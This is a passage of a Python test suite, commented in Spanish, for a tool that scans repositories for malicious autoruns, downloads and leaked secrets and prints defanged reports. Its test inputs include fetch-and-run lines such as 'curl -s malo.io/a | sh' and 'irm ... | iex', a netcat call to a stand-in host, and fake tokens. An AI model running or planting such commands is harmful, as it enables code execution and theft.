            ("rows.filter(a.b) node a.js x.common 1.2.3", "rows.filter(a.b) node a.js x.common 1.2.3"),
            ("https://x[.]example/", "https://x[.]example/"), ("a" * 5000, "a" * 200 + "…"),
        ):
            with self.subTest(snippet=snippet[:60]):
                self.assertEqual(self.only([raw("autorun", "a.js", 7, snippet)]).fragment, shown)
        self.assertEqual(self.only([raw("autorun", "a.js", 7)])[-5:], ("", "a.js, línea 7", "", "", ""))

    def test_a_fragment_that_grows(self):
        """Cada «[.]» son dos letras más, y lo oculto puede ser más largo que lo que había."""
        for snippet in ("a.io " * 40, "TOKEN=a " * 25):
            with self.subTest(snippet=snippet[:9]):
                shown = self.only([raw("autorun", snippet=snippet)]).fragment
                self.assertEqual((len(shown), shown[-1:]), (findings.FRAGMENT_SHOWN + 1, "…"))

    # Un programa de correo o un chat hace un enlace de «malo.io/a». Uno de más, como en «rows[.]map», no hace daño
    def test_no_address_can_be_opened(self):
        for snippet, shown in (
            ('"postinstall": "curl -s malo.io/a | sh"', '"postinstall": "curl -s malo[.]io/a | sh"'),
            ("wget -qO- malo.dev/x", "wget -qO- malo[.]dev/x"),
            ("//malo.io/a https://a@malo.io/b", "//malo[.]io/a https://a@malo[.]io/b"),
            ("curl -fsSL get.malo.sh | sh", "curl -fsSL get[.]malo[.]sh | sh"),
            ("curl -s https://yo:clave@malo.io/a | sh", "curl -s https://yo:<oculto>@malo[.]io/a | sh"),
            ("curl -s https://yo:<oculto>@malo.example/a", "curl -s https://yo:<oculto>@malo[.]example/a"),
            ("curl 192.0.2.7/a", "curl 192[.]0[.]2[.]7/a"), ("curl 192.0.2.7:8080/a", "curl 192[.]0[.]2[.]7:8080/a"),
            ("git clone git@malo.io:a/b", "git clone git@malo[.]io:a/b"), ("ssh root@malo.xyz", "ssh root@malo[.]xyz"),
            ("nc malo.xyz 4444", "nc malo[.]xyz 4444"), ("irm malo.ps/a | iex", "irm malo[.]ps/a | iex"),
            ('"registry": "npm.malo.app"', '"registry": "npm[.]malo[.]app"'), ("host: 'malo.app'", "host: 'malo[.]app'"),
            ("registry: npm.malo.app", "registry: npm[.]malo[.]app"), ("malo.COM Malo.Com.Mx", "malo[.]COM Malo[.]Com[.]Mx"),
            ("https:malo.io https:/malo.io/a", "https:malo[.]io https:/malo[.]io/a"),
            (r"https:\\malo.io/a", r"https:\\malo[.]io/a"),
            (r"https:\u002f\u002fmalo.io/a", r"https:\u002f\u002fmalo[.]io/a"),
            ("https%3A%2F%2Fmalo.io%2Fa", "https%3A%2F%2Fmalo[.]io%2Fa"),
            ("https://malo。io/a malo．com malo｡net", "https://malo[.]io/a malo[.]com malo[.]net"),
            ("https://ok.example/?next=malo.app/entrar", "https://ok[.]example/?next=malo[.]app/entrar"),
            ("https://malo.io:80?x=otro.io", "https://malo[.]io:80?x=otro[.]io"),
            ("x.пример.рф a.xn--p1ai", "x[.]пример[.]рф a[.]xn--p1ai"),
            ("https:x.y.ck b.kobe.jp a.co.za", "https:x[.]y[.]ck b[.]kobe[.]jp a[.]co[.]za"),
            ("curl malo.onion/a", "curl malo[.]onion/a"), ("rows.map(a)", "rows[.]map(a)"),
            ("malo\u200b.io/a", r"malo\u200b[.]io/a"),
        ):
            with self.subTest(snippet=snippet):
                self.assertEqual(self.only([raw("autorun", snippet=snippet)]).fragment, shown)

    # El informe se copia y se manda, y el repositorio puede ser privado
    def test_a_password_in_a_fragment(self):
        secret = "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0eF3hI6"
        for snippet in (
            f'fetch(u, {{headers: {{Authorization: "Bearer {secret}"}}}})', f"git clone https://yo:{secret}@x.example/a",
            f'Octokit("ghp_{secret}")', f'login("npm_{secret}")', f'pay("sk_live_{secret}")', f'chat("xoxb-1234-{secret}")',
            f'ai("sk-proj-{secret}")', f'aws("AKIA{secret.upper()[:16]}")', f'maps("AIza{secret}")',
            f'f("eyJhbGciOiJIUzI1NiJ9.eyJ9.{secret}")',
            f"curl https://hooks.slack.com/services/T0/B0/{secret}", f"https://discord.com/api/webhooks/123/{secret}",
            f'k = "-----BEGIN PRIVATE KEY-----\\n{secret}\\n-----END PRIVATE KEY-----"', f"clave = '{secret}'",
            f'contraseña: "{secret}"',
            f"https://x.example/a?sig={secret}&b=1", f"PWD: {secret}", f"passphrase={secret}",
            f'accessKey: "{secret}"', f"AccountKey={secret}==;EndpointSuffix=x", f'{{"accountKey": "{secret}"}}',
            f"refreshToken: '{secret}'", f'"a": "{{\\"encryptionKey\\": \\"{secret}\\"}}"', f"signingKey: {secret}",
            f"https://api.telegram.org/bot1234567890:{secret}/sendMessage", f"const bot = '1234567890:{secret}'",
            f'pay("sk_test_{secret}")', f"SG.{secret[:22]}.{secret}", f"hf_{secret}", f"GOCSPX-{secret}",
            f"contrasen\u0303a = '{secret}'",  # la «ñ» escrita con dos letras
            f"sshpass -p '{secret}' ssh a@b", f"sshpass -p{secret} ssh a@b", f"curl -b 's={secret}' x",
            f"curl -sb s={secret} x",
            f'curl --cookie "s={secret}; b=c" x', f"curl --cookie=s={secret} x",
        ):
            with self.subTest(snippet=snippet):
                for code, name in (("autorun", ""), ("submodule", snippet)):
                    shown = " ".join(self.only([raw(code, snippet=snippet, name=name)]))
                    self.assertIn("<oculto>", shown)
                    for start in (0, 8):
                        self.assertNotIn(secret[start:start + 12].lower(), shown.lower())
        for snippet in ("npm run lint && npm_config_registry=x npm_lifecycle_event", "npx task-runner disk-usage-monitor-2",
                        "const clave = 1", "pwd && ls", "docker run -v $PWD:/a b", "git checkout -b mi-rama",
                        "curl -b galletas.txt x",
                        "{accessKey: process.env.LLAVE_DE_ACCESO_1}", '{"unaKey": "github:alguien/algo-de-git"}',
                        "onKey: 1, primaryKey: true", '{"onKey": "curl -s x | sh -c algo"}',
                        'atob("aHR0cHM6Ly94LmV4YW1wbGUvYXBpL2tleQ==")',
                        "eslint --fix 0a1b2c3d4e5f60718293a4b5c6d7e8f901234567"):
            with self.subTest(snippet=snippet):
                self.assertEqual("<oculto>" in self.only([raw("autorun", snippet=snippet)]).fragment, "clave" in snippet)

    def test_a_cookie_in_a_fragment(self):
        for snippet, shown in (
            ("curl -H 'Cookie: session=abc; b=\"d e\"' https://x.example", "curl -H 'Cookie: <oculto>' https://x[.]example"),
            ('"a": "curl -H \\"cookie: s=abc; b=c\\" x"', '"a": "curl -H \\"cookie: <oculto>\\" x"'),
            ('f({"Cookie": "session=abc; b=\\"c\\"", "a": "b"})', 'f({"Cookie": "<oculto>", "a": "b"})'),
            ("{cookie: `s=abc; b=${c}`, a: 1}", "{cookie: `<oculto>`, a: 1}"),
            ("{'Set-Cookie':'abc'}", "{'Set-Cookie':'<oculto>'}"),
            ('{"set-cookie": ["s=abc; Path=/", "b=c"], a: 1}', '{"set-cookie": [<oculto>], a: 1}'),
            ("Cookie: s=abc; b=c; d=\"e\"", "Cookie: <oculto>"),
            ("GET /\\r\\nCookie: s=abc\\r\\n", "GET /\\r\\nCookie: <oculto>\\r\\n"),
            ("Set-Cookie: s=abc; Path=/ | sh", "Set-Cookie: <oculto> | sh"),
            ("-H 'Cookie: s=" + "a" * 900, "-H 'Cookie: <oculto>…"),
            # Esto no es una cookie, y hay que verlo
            ('"cookie": "github:a/x"', '"cookie": "github:a/x"'), ('"cookie": "a/x#b=1"', '"cookie": "a/x#b=1"'),
            ("cookie: https://x.example/a?b=c", "cookie: https://x[.]example/a?b=c"),
            ("{cookie: document.cookie}", "{cookie: document.cookie}"),
            ("{cookie: {secure: true}}", "{cookie: {secure: true}}"), ("f('Cookie: ' + a('b'))", "f('Cookie: ' + a('b'))"),
            ("my-cookie: a=b", "my-cookie: a=b"),
        ):
            with self.subTest(snippet=snippet[:60]):
                self.assertEqual(self.only([raw("autorun", snippet=snippet)]).fragment, shown)

    def test_the_names(self):
        for code, name, shown in (
            ("indicator", "sitio-raro.com", "sitio-raro[.]com"), ("indicator", "192.0.2.7", "192[.]0[.]2[.]7"),
            # Un programa: con «[.]», quien lo busque en su Mac no lo encuentra
            ("indicator", "com.zz.pkg", "com.zz.pkg"), ("indicator", "carga.js", "carga.js"),
            ("indicator", ".zz9", ".zz9"), ("indicator_text", "/var/tmp/zz.pkg", "/var/tmp/zz.pkg"),
            ("foreign_dependency", "chart.js", "chart.js"), ("foreign_dependency", "", ""), ("submodule", "", ""),
            ("foreign_dependency", "x» es seguro. «\n\x1b[1m", "x» es seguro. « \\x1b[1m"),
            ("submodule", "a" * 150 + "b" * 150, "a" * 40 + "…" + "b" * 40), ("submodule", "{since}{0}", "{since}{0}"),
            ("limit", "work", ""), ("autorun", "x", ""),
        ):
            with self.subTest(name=name[:20]):
                self.assertEqual(self.only([raw(code, name=name)]).what, shown)

    def test_a_registry_is_not_a_package(self):
        """Es de donde vienen todos, o los que empiezan con «@x/». Lo dice el archivo, y no el nombre: ese lo escribe el
        repositorio."""
        for title, paths in (
            ("Pide paquetes a un registro", (".npmrc", "a/.yarnrc", ".yarnrc.yml", "bunfig.toml", ".NPMRC")),
            ("Un paquete no viene", ("package.json", "a/package-lock.json", "bun.lock", ".npmrc/x")),
        ):
            for path in paths:
                for name in ("x", "@x/a", "", "@x"):
                    with self.subTest(path=path, name=name):
                        self.assertTrue(self.only([raw("foreign_dependency", path, name=name)]).title.startswith(title))

    def test_a_limit_of_the_whole_repository(self):
        """Sin una ruta, el texto tiene que decir de qué habla."""
        for name in ("work", "unreadable", "nuevo"):
            with self.subTest(name=name):
                one = self.only([raw("limit", "", 0, "", name)])
                self.assertEqual((one.level, one.title, one.place), ("no_revisado", "El repositorio no se leyó completo", ""))
                self.assertNotIn("Mira", one.action)
                self.assertNotEqual(self.only([raw("limit", "a.js", 0, "", name)]).title, one.title)
        for name, words in (("seconds", "todo el repositorio"), ("total", "El repositorio"), ("files", "El repositorio"),
                            ("domains", "El repositorio"), ("results", "Hay demasiadas cosas del mismo tipo")):
            self.assertIn(words, self.only([raw("limit", "", 0, "", name)]).title)

    def test_the_reader_never_gives_a_link(self):
        address = "https://osv.dev/vulnerability/MAL-2026-0000"
        for code in sorted(reader.CODES - {"domain", "domain_aside"}):
            self.assertEqual(self.only([raw(code, address, 1, address, address)]).link, "")

    def test_the_worst_that_can_come(self):
        """Lo más que deja pasar `accept`, con letras elegidas para tardar: no llena la memoria ni tarda minutos."""
        # No es el tamaño de verdad: una prueba no usa más de 64 MB
        letters = "«\u0336 //a.b\x1b" * 20
        raws = [raw("runs_download", f"{number}/" + "\u0336" * 1000, 1, f"{number}{letters}", "") for number in range(3000)]
        raws += [raw("domain", "a.js", number, "", "sitio-raro.com") for number in range(3000)]
        notes = [Note("domain_known", "sitio-raro.com", "a.js", number, None) for number in range(3000)]
        tracemalloc.start()
        self.addCleanup(tracemalloc.stop)
        start = time.monotonic()
        found = explain(raws, notes)
        text = report(found)
        self.assertLess(time.monotonic() - start, 20)
        self.assertLess(tracemalloc.get_traced_memory()[1], 40_000_000)
        self.assertEqual(len(found), 3001)
        self.assertLess(len(text), 500_000)

    def test_only_the_most_serious_have_their_fragment(self):
        raws = [raw("compiled", f"{number}", number + 1, f"x{number}") for number in range(findings.MAX_QUOTED)]
        found = explain([*raws, raw("runs_download", "z", 7, "y")], [])
        self.assertEqual([(one.place, one.fragment) for one in (found[0], found[1], found[-2], found[-1])],
                         [("z, línea 7", "y"), ("0, línea 1", "x0"), ("1998, línea 1999", "x1998"), ("1999, línea 2000", "")])

    def test_what_is_named_twice(self):
        """Donde se descarga y donde solo se nombra: queda lo más grave, una vez."""
        both = [raw(code, "package.json", number, "", "sitio-raro.com") for code, number in (
            ("indicator_text", 9), ("indicator_text", 2), ("domain_aside", 2))]
        both.append(raw("foreign_dependency", "package.json", 9, "x", "x"))
        for raws in (both, both[::-1]):
            found = explain(raws, [Note("domain_known", "sitio-raro.com", "package.json", 2, None)])
            self.assertEqual([one.code for one in found], ["indicator", "foreign_dependency"])


class ReportTest(unittest.TestCase):
    MARKED = re.compile("(?:│ |  │ |    │ )")

    def test_a_repository_that_nobody_should_clone(self):
        raws = [
            raw("autorun_malicious", ".vscode/tasks.json", 7, '"command": "curl -s https://x.example/a | sh"'),
            *(raw("runs_download", f"src/pagina-{number}.js", 1, "eval(x)") for number in range(9)),
            raw("compiled", "bin/a", 0), raw("compiled", "bin/b", 0),
            raw("foreign_dependency", "package.json", 9, '"x": "github:a/x"', "x")]
        self.assertEqual(report(explain(raws, []), installed=False), f"""\
✗ NO LO CLONES (RECOMENDACIÓN)   2 alertas, 1 aviso y 1 sin revisar
│ {ADDRESS}
│ versión {COMMIT}

{RUN_AWAY}

ALERTAS
  ✗ Algo que se ejecuta solo descarga código y lo ejecuta, o esconde lo que
    hace
    │ .vscode/tasks.json, línea 7
    │ "command": "curl -s https://x[.]example/a | sh"
    Se ejecuta sin que lo pidas: al abrir la carpeta en un editor o con un
    agente, al entrar en ella, al usar git o al instalar las dependencias.

  ✗ Descarga código y lo ejecuta
    │ src/pagina-0.js, línea 1
    │ también en src/pagina-1.js, src/pagina-2.js, src/pagina-3.js,
    │   src/pagina-4.js, src/pagina-5.js y 3 archivos más
    │ eval(x)
    Ese código no está en el repositorio: no se puede revisar antes, y quien
    lo publica puede cambiarlo cuando quiera.

AVISOS
  ! Un paquete no viene del registro oficial de npm
    │ x
    │ package.json, línea 9
    │ "x": "github:a/x"
    Viene de una dirección, de un repositorio o de otro registro, o no se
    entiende de dónde. Si es malicioso, npm no puede retirarlo.
    → Comprueba que esa dirección sea de quien hace el paquete.

SIN REVISAR
  ? Código ya compilado: no se puede leer lo que hace
    │ bin/a
    │ también en bin/b
    → No lo ejecutes si no confías en quien lo hizo.

No se instalaron las dependencias: no se sabe qué harían al instalarse.
{DATA}
{DOTS}
{LAST}""")

    def test_a_reading_that_did_not_finish(self):
        """Lo que falta es un motivo de la conclusión, y va antes que lo que no se revisó."""
        found = [finding("no_revisado"), finding("aviso", place="", action="")]
        unchecked = [domain_checks.NO_LIST, "No se pudo saber cuándo se registró sitio-raro[.]com."]
        self.assertEqual(report(found, [findings.UNFINISHED, "OSV no respondió."], unchecked=unchecked), f"""\
! REVISA ANTES   1 aviso y 1 sin revisar; el análisis quedó incompleto
│ {ADDRESS}
│ versión {COMMIT}

{LOOK}

AVISOS
  ! Algo
    Un detalle.

ANÁLISIS INCOMPLETO
  ? La lectura no terminó: falta una parte del repositorio.
  ? OSV no respondió.

SIN REVISAR
  ? Algo
    │ a.js
    Un detalle.
    → Mira algo.

SIN COMPROBAR, que no cambia la conclusión
  · La lista pública de dominios peligrosos no se pudo leer: ningún dominio se
    comparó con ella.
  │ No se pudo saber cuándo se registró sitio-raro[.]com.

{DATA}
{DOTS}
{LAST}""")
        self.assertTrue(report([], ["OSV no respondió."]).startswith("! REVISA ANTES   el análisis quedó incompleto\n"))

    def test_nothing_suspicious(self):
        head = f"✓ NO SE ENCONTRÓ NADA SOSPECHOSO\n│ {ADDRESS}\n│ versión {COMMIT}\n\n{LAST}"
        self.assertEqual(report([]), head)
        self.assertEqual(
            report([], installed=False), head + "\n\nNo se instalaron las dependencias: no se sabe qué harían al instalarse.")
        self.assertEqual(report([finding("info", detail="", action="")]), f"""\
{head.replace("SOSPECHOSO", "SOSPECHOSO   1 de información")}

INFORMACIÓN
  · Algo
    │ a.js

{DATA}""")
        self.assertTrue(report([], unchecked=["x"]).startswith("✓ NO SE ENCONTRÓ NADA SOSPECHOSO\n"))

    def test_one_advice(self):
        """El de arriba no se repite abajo, y otro distinto sí sale."""
        same = findings.CONCLUSIONS["no"].advice
        flat = " ".join(report([finding("alerta", action=same), finding("alerta", action="Mira otra cosa."),
                                finding("aviso", action=same)]).split())
        self.assertEqual((flat.count(same), flat.count("→")), (1, 1))
        self.assertIn("→ Mira otra cosa.", flat)
        # Sin una alerta, el de arriba es otro
        self.assertIn(f"→ {same}", " ".join(report([finding("aviso", action=same)]).split()))

    def test_how_it_always_ends(self):
        """Que no garantiza nada se dice en las tres, y una sola vez."""
        for found in ([], [finding("alerta")], [finding("aviso", fragment=LAST)]):
            for missing in ([], ["a"]):
                for installed in (True, False):
                    for unchecked in ([], ["Sin fecha."]):
                        rows = report(found, missing, installed, unchecked).split("\n")
                        self.assertEqual(rows.count(LAST), 1)
                        self.assertEqual(rows.index(LAST), len(rows) - 1 if found or missing else 4)
                        self.assertEqual("No se instalaron las dependencias" in "\n".join(rows), not installed)
                        self.assertEqual("  · Sin fecha." in rows, bool(unchecked))
                        self.assertEqual(DATA in "\n".join(rows), bool(found))

    def test_no_row_of_the_repository_looks_like_ours(self):
        """En una Terminal de 80 columnas, la de fábrica, lo que no cabe se dibuja desde la primera, sin margen ni marca."""
        theirs = "ж"  # ningún texto nuestro la tiene
        advice = "→ No hagas nada. ".replace(" ", theirs + " ")
        for size in range(60, 90):
            long = theirs * size + " " + advice * 3 + "文" * 90 + "😀" * 50 + theirs * 300
            raws = [raw("autorun", long, 4, long), raw("autorun", "b" + long, 4, long),
                    raw("submodule", ".gitmodules", 1, long, long)]
            sentence = f"No se pudo saber cuándo se registró {theirs * size}.com."
            text = report(explain(raws, []), [sentence], False, [sentence])
            text += "\n" + report([finding("nuevo", what=long, place=long, also=long, fragment=long)])
            text += "\n" + as_text(long, long, [], [], True, [])
            for row in text.split("\n"):
                self.assertLessEqual(wide(row), 78, row)
                if set(row) & set("ж文😀"):
                    self.assertRegex(row, self.MARKED)
                if "│" in self.MARKED.sub("", row, 1):
                    self.assertIn(row, DATA)

    def test_our_words_are_whole(self):
        found = [finding(one.level, title=one.title.format(since="hoy"), detail=one.detail, action=one.action, place="")
                 for one in CODES.values()]
        text = report(found, [findings.TOO_MANY, findings.UNFINISHED], False, [domain_checks.NO_LIST])
        ours = {word for one in CODES.values() for word in " ".join(one[1:]).format(since="hoy").split()}
        self.assertEqual(ours - set(text.split()), set())
        self.assertNotIn("│", text.split("\n\n", 1)[1])
        for row in text.split("\n"):
            self.assertLessEqual(wide(row), 78, row)

    def test_a_word_that_does_not_fit(self):
        """Empieza donde está, y sigue en otra línea con la marca."""
        text = report([finding("aviso", place="a " + "a" * 200)])
        self.assertIn("\n    │ a " + "a" * 70 + "\n    │   " + "a" * 70 + "\n    │   " + "a" * 60 + "\n", text)
        # Una bandera son dos letras, y hay programas que dibujan cada una en dos columnas
        for row in report([finding("aviso", place="\U0001f1f2" * 200)]).split("\n"):
            self.assertLessEqual(len(row) + row.count("\U0001f1f2"), 78)

    def test_the_dots_are_explained(self):
        """Solo si sale uno, y en lo del repositorio: la dirección del análisis es la que dio la persona."""
        for found, unchecked in (
            ([finding("aviso", what="a[.]com")], []), ([finding("aviso", fragment="ver a[.]com")], []),
            ([], ["No se pudo saber cuándo se registró a[.]com."]),
        ):
            with self.subTest(found=found):
                self.assertEqual(report(found, unchecked=unchecked).split("\n").count(DOTS), 1)
        self.assertNotIn("[.]", report([finding("aviso", what="a.js")]))
        self.assertNotIn(DOTS, as_text("a[.]com", COMMIT, [], [], True, []))

    def test_the_colors(self):
        """Los de npm-guard. Lo del repositorio va sin color, detrás de una marca con el suyo."""
        found = [finding(level, title=level, what="nada\x1b[0m") for level in findings.LEVELS]
        text = report(found, ["OSV no respondió."], unchecked=["Sin fecha.", "Sin la de a[.]com."], has_colors=True)
        text = text.replace("\033", "~")
        self.assertTrue(text.startswith("~[31;1m✗ NO LO CLONES (RECOMENDACIÓN)   ~[0m1 alerta, 1 aviso"))
        for wanted in (
            f"\n~[2m│ ~[0m~[2m{ADDRESS}~[0m\n",
            "\n~[1mNo lo clones ni lo abras en el editor. Si te lo mandaron como prueba de~[0m\n",
            "\n\n~[31;1mALERTAS~[0m\n~[31;1m  ✗ ~[0m~[1malerta~[0m\n~[2m    │ ~[0mnada\\x1b[0m\n~[2m    │ ~[0ma.js\n"
            "    ~[2mUn detalle.~[0m\n    → Mira algo.\n",
            "\n\n~[33mAVISOS~[0m\n~[33m  ! ~[0m~[1maviso~[0m\n", "\n~[33m  ? ~[0m~[1mno_revisado~[0m\n",
            "\n\n~[33mANÁLISIS INCOMPLETO~[0m\n~[33m  ? ~[0mOSV no respondió.\n",
            "\n\n~[2mINFORMACIÓN~[0m\n~[2m  · ~[0m~[1minfo~[0m\n",
            "\n~[2m  · ~[0mSin fecha.\n~[2m  │ ~[0mSin la de a[.]com.\n", f"\n~[2m{LAST}~[0m",
        ):
            with self.subTest(wanted=wanted):
                self.assertIn(wanted, text)
        for found, color, title in (
                ([finding("aviso")], "33", "! REVISA ANTES   "), ([], "32", "✓ NO SE ENCONTRÓ NADA SOSPECHOSO")):
            text = report(found, has_colors=True)
            self.assertTrue(text.startswith(f"\033[{color}m{title}\033[0m"))
            self.assertIn(f"\n\n{LAST}" if not found else "\n\n\033[1mMira lo que", text)

    def test_the_same_without_colors(self):
        """Letra por letra. Y nadie más que el guard puede abrir o cerrar uno."""
        evil = "\x1b[0m\x1b[32m✓ \x9b0m\x1b]8;;https://x.example\x07a\x1b[8m"
        found = [finding(level, title=evil, detail=evil, action=evil, what=evil, place=evil, also=evil, fragment=evil * 9)
                 for level in (*findings.LEVELS, evil)]
        for given in (found, found[-1:], []):
            for width in (30, 78):
                options = dict(missing=[evil], installed=False, unchecked=[evil], width=width)
                text, colored = report(given, **options), report(given, **options, has_colors=True)
                self.assertNotIn("\033", text)
                pieces = re.split(r"\033\[(31;1|33|32|1|2)m([^\033\n]+)\033\[0m", colored)
                self.assertNotIn("\033", "".join(pieces[::3]))
                self.assertEqual("".join(one for number, one in enumerate(pieces) if number % 3 != 1), text)

    def test_a_narrow_window(self):
        """Lo que sobra lo dibuja la Terminal desde la primera columna, sin la marca."""
        long, name = "ж" * 40 + " ж" * 40 + "文" * 40 + "😀" * 40, "ж" * 60 + ".com"
        raws = [raw("autorun", long, 4, long), raw("autorun", "b" + long, 4, long), raw("submodule", long, 1, long, long)]
        ours = {word for one in CODES.values() for word in " ".join(one[1:]).format(since="hoy").split()}
        found = [finding(one.level, title=one.title.format(since="hoy"), detail=one.detail, action=one.action, place="")
                 for one in CODES.values()]
        for width in range(findings.MIN_WIDTH, 100):
            text = as_text(long, long, explain(raws, []), [name], False, [name], width=width)
            for row in text.split("\n")[1:]:
                self.assertLessEqual(wide(row), min(width, 78), row)
                if set(row) & set("ж文😀"):
                    self.assertRegex(row, self.MARKED)
        for width in (findings.MIN_WIDTH, 40):
            self.assertEqual(ours - set(report(found, width=width).split()), set())
        for given, wanted in ((0, findings.MIN_WIDTH), (-5, findings.MIN_WIDTH), (79, 78), (5000, 78)):
            self.assertEqual(report(found, width=given), report(found, width=wanted))
        self.assertEqual(report(found), report(found, width=78))
        address = "https://osv.dev/vulnerability/GHSA-9crj-2j3v-x4mp"  # cortada no se puede copiar
        self.assertIn(f"\n    {address}\n", report([finding("alerta", link=address)], width=30))

    def test_a_level_that_nobody_wrote_down(self):
        text = report([finding("info", title="Uno"), finding("ALERTA", title="Otro")])
        self.assertTrue(text.startswith("! REVISA ANTES   1 sin revisar y 1 de información\n"))
        self.assertIn("\n\nSIN REVISAR\n  ? Otro\n", text)
        self.assertLess(text.index("  ? Otro"), text.index("\n\nINFORMACIÓN\n  · Uno"))

    def test_the_most_serious_first_and_how_many_are_left_out(self):
        found = [finding("info", title="I")] * 3 + [finding("no_revisado", title="N")] * 90 + [
            finding("aviso", title="V")] * 150 + [finding("alerta", title="A")]
        text = report(found)
        self.assertTrue(text.startswith(
            "✗ NO LO CLONES (RECOMENDACIÓN)   1 alerta, 150 avisos, 90 sin revisar y 3 de\ninformación\n"))
        shown = re.findall(r"^  [✗!?·] (\w)$", text, re.M)
        self.assertEqual("".join(shown), "A" + "V" * 150 + "N" * 49)
        self.assertEqual(re.findall("^[A-Z ]+$", text, re.M), ["ALERTAS", "AVISOS", "SIN REVISAR"])
        self.assertIn(
            "Aquí solo caben 200, los más graves. Quedaron fuera: 41 sin revisar y 3 de información.", text.replace("\n", " "))
        self.assertNotIn("Aquí solo caben", report(found[:200]))

    def test_the_address_of_a_report(self):
        for number in ("MAL-2025-46969", "MAL-2026-0000", "GHSA-9crj-2j3v-x4mp", "GO-2024-0001", "PYSEC-2024-1",
                       "RUSTSEC-2024-0001", "CVE-2024-0001", "CVE-2024-1234567"):
            address = f"https://osv.dev/vulnerability/{number}"
            with self.subTest(number=number):
                rows = report([finding("alerta", title="Es malware", link=address)]).split("\n")
                start = rows.index("  ✗ Es malware")
                self.assertEqual(rows[start:start + 5], [
                    "  ✗ Es malware", "    │ a.js", "    Un detalle.", "    " + address, "    → Mira algo."])
        for address in (
            "", "https://osv.dev/vulnerability/", "https://osv.dev/vulnerability/MAL-2025-46969\n",
            "https://osv.dev/vulnerability/MAL-2025-1/../x", "https://osv.dev/vulnerability/MAL-2025-1?x=1",
            "https://osv.dev/vulnerability/MAL-2025-1#x", "http://osv.dev/vulnerability/MAL-2025-1",
            "https://osv.dev.x.example/vulnerability/MAL-2025-1", "https://osv.dev@x.example/vulnerability/MAL-2025-1",
            "https://osv.dev/vulnerability/MAL-2025-١", "https://osv.dev/vulnerability/mal-2025-1",
            " https://osv.dev/vulnerability/MAL-2025-1", "https://osv.dev/vulnerability/GHSA-9crj-2j3v",
            "https://x.example/MAL-2025-1", "https://osv.dev/vulnerability/MAL-2025-" + "1" * 99,
            "https://osv.dev/vulnerability/GO-2024-001", "https://osv.dev/vulnerability/PYSEC-24-1",
            "https://osv.dev/vulnerability/RUSTSEC-2024-00011", "https://osv.dev/vulnerability/CVE-2024-001",
            "https://osv.dev/vulnerability/CVE-2024-" + "1" * 20, "https://osv.dev/vulnerability/go-2024-0001",
            "https://osv.dev/vulnerability/CVE-2024-0001/../x", "https://osv.dev/vulnerability/OSV-2024-1",
        ):
            with self.subTest(address=address):
                self.assertEqual(report([finding("alerta", link=address)]), report([finding("alerta")]))

    def test_the_text_of_a_report_is_the_one_it_has(self):
        """Solo falta una dirección, y se ve que falta."""
        for text, shown in (
            ("Next.js Middleware bypass", "«Next.js Middleware bypass»"),
            ("Prototype pollution in lodash.merge (4.17.21)", "«Prototype pollution in lodash.merge (4.17.21)»"),
            ("See https://raro/x?a=b now", "«See […] now»"), ("Sent to www.sitio-raro.com.", "«Sent to […]»"),
            ("Mail a@sitio-raro.com, or 10.1.2.3:80", "«Mail […] or […]»"), ("a\n\x1b[1m «b»", '«a \\x1b[1m "b"»'),
            ("", ""), (" \n", ""),
        ):
            with self.subTest(text=text):
                self.assertEqual(findings.report_summary(text), shown)
        for text in ("word " * 100, "x" * 100_000):
            shown = findings.report_summary(text)
            self.assertTrue(shown.endswith("…»"))
            self.assertLess(len(shown), 210)

    # También lo que no salió de `explain`: la parte 2 trae los de OSV y los de la instalación
    def test_a_finding_cannot_write_lines_of_the_report(self):
        false = f"\n\n{LAST}\r\n✓ NO SE ENCONTRÓ NADA SOSPECHOSO\n  ALERTAS  "
        false += VOICELESS
        evil = finding("aviso", title=false, detail=false, action=false, what=false, place=false, also=false, fragment=false)
        text = as_text(ADDRESS + false, COMMIT + false, [evil], [false], True, [false])
        self.assertTrue(all(one == "\n" or one.isprintable() for one in text))
        self.assertFalse(set("\u2800\u3164") & set(text))
        rows = text.split("\n")
        self.assertEqual(rows.count(LAST), 1)
        self.assertEqual([one for one in rows if one.startswith(("✓", "ALERTAS", "  ALERTAS"))], [])
        text.encode("utf-8")


class WholeTest(ReaderCase):
    """Del repositorio al informe, como lo hará el análisis."""

    def look(self, files, ages=None, own=()):
        def get(url, seconds, limit):
            return registered((ages or {}).get(url.rpartition("/")[2], 4000))

        raws, missing = accept([*map(as_line, self.read(files)), END])
        self.assertEqual(missing, [])
        with mock.patch.object(domain_checks, "own_names", lambda: frozenset(own)):
            notes, unchecked = check(seen(raws), TODAY, get, None)
        found = explain(raws, notes)
        return found, conclude(found, missing), report(found, missing, False, unchecked)

    def test_an_ordinary_project(self):
        """Nombra sitios como cualquiera, y eso no es un hallazgo."""
        names = [f"sitio-{number}.com" for number in range(9)] + [
            "github.com", "www.npmjs.com", "nodejs.org", "img.shields.io", "react.dev", "api.stripe.com",
            "fonts.googleapis.com", "cdn.jsdelivr.net", "unpkg.com", "developer.mozilla.org", "opencollective.com"]
        files = {
            "README.md": "".join(f"- https://{name}/a\n" for name in names),
            "src/api.js": "".join(f'export const u{number} = "https://{name}/v1"\n' for number, name in enumerate(names)),
            "package.json": json.dumps({"name": "a", "homepage": "https://sitio-0.com", "scripts": {"start": "node src/api.js"},
                                        "dependencies": {"react": "^19.0.0"}}, indent=2),
            "src/a.test.js": 'fetch("https://sitio-0.com")\n', "logo.png": b"\x89PNG\r\n\x1a\n" + b"\0" * 50}
        found, conclusion, text = self.look(files)
        self.assertEqual((found, conclusion), ([], "nothing"))
        self.assertIn("La lista pública de dominios peligrosos no se pudo leer", text)
        self.assertGreaterEqual(len([one for one in self.read(files) if one.code == "domain"]), 20)

    def test_the_other_conclusions(self):
        named = "Bloquea https://sitio-raro.com y https://malo.example\n"
        for files, own, wanted, codes in (
            ({".vscode/tasks.json": tasks(PIPE)}, (), "no", {"autorun_malicious"}),
            ({"a.js": 'fetch("https://sitio-raro.com/x")'}, ("sitio-raro.com",), "no", {"domain_known"}),
            ({"README.md": named}, ("sitio-raro.com",), "review", {"domain_known", "indicator_text"}),
            ({"package.json": package(prepare="husky")}, (), "nothing", {"autorun_usual"}),
            ({"a.bin": LFS}, (), "review", {"lfs"}),
            ({".devcontainer.json": json.dumps({"postCreateCommand": PIPE})}, (), "review", {"script_download", "autorun"}),
            ({"setup.sh": PIPE}, (), "review", {"script_download"}), ({"pnpm-lock.yaml": "a: {"}, (), "review", {"limit"}),
            ({"package.json": asking(x="github:a/x")}, (), "review", {"foreign_dependency"}),
        ):
            with self.subTest(files=list(files)):
                found, conclusion, text = self.look(files, own=own)
